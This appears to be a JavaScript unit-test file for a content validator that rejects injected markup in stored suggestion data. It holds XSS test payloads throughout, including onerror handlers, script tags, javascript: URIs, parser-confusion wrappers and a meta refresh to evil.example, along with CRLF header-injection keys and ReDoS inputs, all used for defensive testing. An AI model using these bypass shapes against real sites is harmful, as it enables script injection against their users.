    ['a title wrapper', { body: '<title><script type="application/ld+json">"</title><img src=x onerror=alert(1)>"</script>' }, 'inline event handler'],
    // `style` is a text-only element too, but the blanket rule on it fires first.
    ['a style wrapper', { body: '<style><script type="application/ld+json">"</style><img src=x onerror=alert(1)>"</script>' }, 'disallowed <style>'],
    ['an unclosed wrapper displaces everything after it', { body: '<textarea><script type="application/ld+json">"<img src=x onerror=alert(1)>"</script>' }, 'inline event handler'],
    // A close tag whose name merely starts with the wrapper's does not close it.
    ['a close tag that only prefix-matches the wrapper', { body: '<textarea><script type="application/ld+json">"</textareax><img src=x onerror=alert(1)>"</script>' }, 'inline event handler'],
    // The wrapper's own tag has to be parsed before its body begins.
    ['a quoted > in the wrapper attributes', { body: '<textarea title="a>b"><script type="application/ld+json">"</textarea><img src=x onerror=alert(1)>"</script>' }, 'inline event handler'],
    // `<!` with no `--` is a bogus comment: it ends at the first `>`, not `-->`.
    ['a bogus comment wrapper', { body: '<!<script type="application/ld+json">"><img src=x onerror=alert(1)>"</script>' }, 'inline event handler'],
    ['an opener inside a quoted attribute value', { body: '<p title="<script type=\'application/ld+json\'>"><img src=x onerror=alert(1)>"</script>' }, 'inline event handler'],
    // A second opening inside an unterminated first one: the first block is
    // rejected for never closing, so the second is never reached.
    ['a second opening inside an unterminated first one', { body: '<script type="application/ld+json">{"a":"<script type=\\"application/ld+json\\">{\\"b\\":1}"}' }, 'never closed'],
    // A wrapper opening whose tag never ends displaces the rest of the string,
    // but not a block that already closed before it.
    ['a wrapper opening that never ends, after a real block', { body: '<script type="application/ld+json">{"a":1}</script><textarea x="y' }, null],
    // A real block is unaffected: its body is benign markup on its own merits.
    ['a block after a closed wrapper', { body: '<title>t</title><script type="application/ld+json">{"a":"<b>x</b>"}</script>' }, null],
    ['two blocks in a row', { body: '<script type="application/ld+json">{"a":"<b>1</b>"}</script><script type="application/ld+json">{"a":"<b>2</b>"}</script>' }, null],
  ]);

  // Two adjacent quantifiers that can both match whitespace make the engine try
  // every split of a run before giving up, which is quadratic in its length —
  // and a single scanned string may be up to MAX_SCANNED_CHARS long. The tag
  // scan has the same exposure: a tag opening inside a tag span used to restart
  // the attribute parse without bounding it.
  //
  // The budget is deliberately loose. Each case is quadratic-or-linear, not
  // fast-or-slow: the shapes below took tens of seconds before these bounds and
  // single-digit milliseconds after, so a wide margin still fails decisively
  // while leaving room for a loaded CI runner.
  describe('scanning is linear in the length of the input', () => {
    const budgetMs = 5000;

    const underBudget = (value) => {
      const started = Date.now();
      const result = validateSuggestionDataContent(value);
      expect(Date.now() - started).to.be.below(budgetMs);
      return result;
    };

    it('does not backtrack over a long run after a markdown target', () => {
      expect(underBudget({ body: `](${' '.repeat(200000)})` })).to.be.null;
    });

    it('does not backtrack over a long run inside a css url', () => {
      expect(underBudget({ body: `url(${' '.repeat(200000)})` })).to.be.null;
    });

    it('does not re-walk the tail once per unterminated tag opening', () => {
      expect(underBudget({ body: '<a '.repeat(100000) })).to.be.null;
    });

    it('does not re-read the tail once per JSON-LD opening', () => {
      const opening = '<script type="application/ld+json">';
      expect(underBudget({ body: `${opening.repeat(50000)}{"a":1}</script>` })).to.be.null;
    });

    it('still reads a target through a run of angle brackets', () => {
      expect(validateSuggestionDataContent({ body: '[x](<<javascript:alert(1)>)' }))
        .to.contain('disallowed URI scheme');
    });
  });

  // An element rule reads the element as a whole, so the exemption has to be the
  // whole element: exempting only the attribute the rule names would let a
  // caller keep a stored `http-equiv` and point its `content` somewhere new.
  describe('stored HAST elements that trip an element rule', () => {
    const storedMeta = () => ({
      type: 'element',
      tagName: 'meta',
      properties: { httpEquiv: 'refresh', content: '0;url=https://legacy.example' },
      children: [],
    });

    it('accepts an unrelated edit when a stored node trips the meta rule', () => {
      expect(validateSuggestionDataContent(
        { head: storedMeta(), note: 'new' },
        { previousData: { head: storedMeta(), note: 'old' } },
      )).to.be.null;
    });

    it('accepts an unrelated edit when a stored node trips the link rule', () => {
      const storedLink = () => ({
        type: 'element',
        tagName: 'link',
        properties: { rel: ['import'], href: '/legacy.html' },
        children: [],
      });
      expect(validateSuggestionDataContent(
        { head: storedLink(), note: 'new' },
        { previousData: { head: storedLink(), note: 'old' } },
      )).to.be.null;
    });

    it('rejects a retarget of the stored element', () => {
      const retargeted = storedMeta();
      retargeted.properties.content = '0;url=https://evil.example';
      expect(validateSuggestionDataContent(
        { head: retargeted },
        { previousData: { head: storedMeta() } },
      )).to.contain('<meta http-equiv>');
    });

    it('rejects an added property on the stored element', () => {
      const widened = storedMeta();
      widened.properties.name = 'refresh';
      expect(validateSuggestionDataContent(
        { head: widened },
        { previousData: { head: storedMeta() } },
      )).to.contain('<meta http-equiv>');
    });

    it('rejects a newly introduced http-equiv', () => {
      expect(validateSuggestionDataContent(
        { head: storedMeta() },
        {
          previousData: {
            head: {
              type: 'element',
              tagName: 'meta',
              properties: { name: 'description', content: 'Buy shoes' },
              children: [],
            },
          },
        },
      )).to.contain('<meta http-equiv>');
    });

    it('rejects the same properties under a tagName the caller changed', () => {
      expect(validateSuggestionDataContent(
        { head: storedMeta() },
        { previousData: { head: { ...storedMeta(), tagName: 'span' } } },
      )).to.contain('<meta http-equiv>');
    });

    it('rejects when the stored node of the same name carried no properties', () => {
      expect(validateSuggestionDataContent(
        { head: storedMeta() },
        { previousData: { head: { type: 'element', tagName: 'meta', children: [] } } },
      )).to.contain('<meta http-equiv>');
    });

    it('rejects when there is nothing stored to compare against', () => {
      expect(validateSuggestionDataContent({ head: storedMeta() }))
        .to.contain('<meta http-equiv>');
    });
  });

  describe('rootPath', () => {
    it('reports the payload under data by default', () => {
      expect(validateSuggestionDataContent({ a: '<script>alert(1)</script>' }))
        .to.contain('data.a');
    });

    it('reports a caller-named field under that name', () => {
      expect(validateSuggestionDataContent('<script>alert(1)</script>', { rootPath: 'skipDetail' }))
        .to.match(/^skipDetail /);
    });
  });

  // Messages reach the client through `badRequest()`, which copies them into the
  // `x-error` response header verbatim, so caller-controlled keys must not be
  // able to carry header-breaking bytes.
  describe('error messages are safe to put in a header', () => {
    it('strips header-breaking characters from a caller-supplied key', () => {
      const message = validateSuggestionDataContent({
        'evil\r\nX-Injected: 1': '<iframe src=x>',
      });
      expect(message).to.not.contain('\r');
      expect(message).to.not.contain('\n');
      expect(message).to.contain('evil__X-Injected:_1');
    });

    it('caps a long key', () => {
      const message = validateSuggestionDataContent({ [`k${'o'.repeat(200)}`]: '<iframe src=x>' });
      expect(message).to.contain('...');
      expect(message.length).to.be.at.most(320);
    });

    it('caps a deeply nested path, keeping the leaf', () => {
      let value = '<iframe src=x>';
      for (let i = 0; i < 40; i += 1) {
        value = { [`segment${i}`]: value };
      }
      const message = validateSuggestionDataContent(value);
      expect(message.length).to.be.at.most(320);
      expect(message).to.contain('<iframe>');
    });
  });

  describe('isValidationLimitError', () => {
    it('is false for a content violation', () => {
      expect(isValidationLimitError(validateSuggestionDataContent({ a: '<iframe src=x>' }))).to.be.false;
    });

    it('is false for a non-string', () => {
      expect(isValidationLimitError(null)).to.be.false;
      expect(isValidationLimitError(undefined)).to.be.false;
    });
  });

  // Asserting `SET.has('x')` would only restate the constant. These pin the
  // behaviour the constant drives, so removing a field from the set fails here.
  describe('exported field sets drive the exemptions', () => {
    it('exempts every member of EXEMPT_FIELDS as a direct string leaf', () => {
      expect(EXEMPT_FIELDS.size).to.be.greaterThan(0);
      for (const field of EXEMPT_FIELDS) {
        expect(
          validateSuggestionDataContent({ [field]: '<script>alert(1)</script>' }),
          `${field} should be exempt`,
        ).to.be.null;
      }
    });

    it('does not exempt a field that is absent from EXEMPT_FIELDS', () => {
      expect(EXEMPT_FIELDS.has('description')).to.be.false;
      expect(validateSuggestionDataContent({ description: '<script>alert(1)</script>' }))
        .to.contain('disallowed <script>');
    });

    it('treats every CAPTURED_SOURCE_FIELDS member as a captured-source subtree', () => {
      expect(CAPTURED_SOURCE_FIELDS.size).to.be.greaterThan(0);
      for (const field of CAPTURED_SOURCE_FIELDS) {
        expect(
          validateSuggestionDataContent({
            issues: [{ [field]: [{ updateFrom: '<iframe src="//x"></iframe>' }] }],
          }),
          `${field} should carry the captured-source exemption`,
        ).to.be.null;
      }
    });

    it('does not extend the captured-source exemption to an arbitrary leaf', () => {
      for (const field of CAPTURED_SOURCE_FIELDS) {
        expect(validateSuggestionDataContent({
          issues: [{ [field]: [{ suggestionValue: '<iframe src="//x"></iframe>' }] }],
        })).to.contain('<iframe>');
      }
    });
  });
});
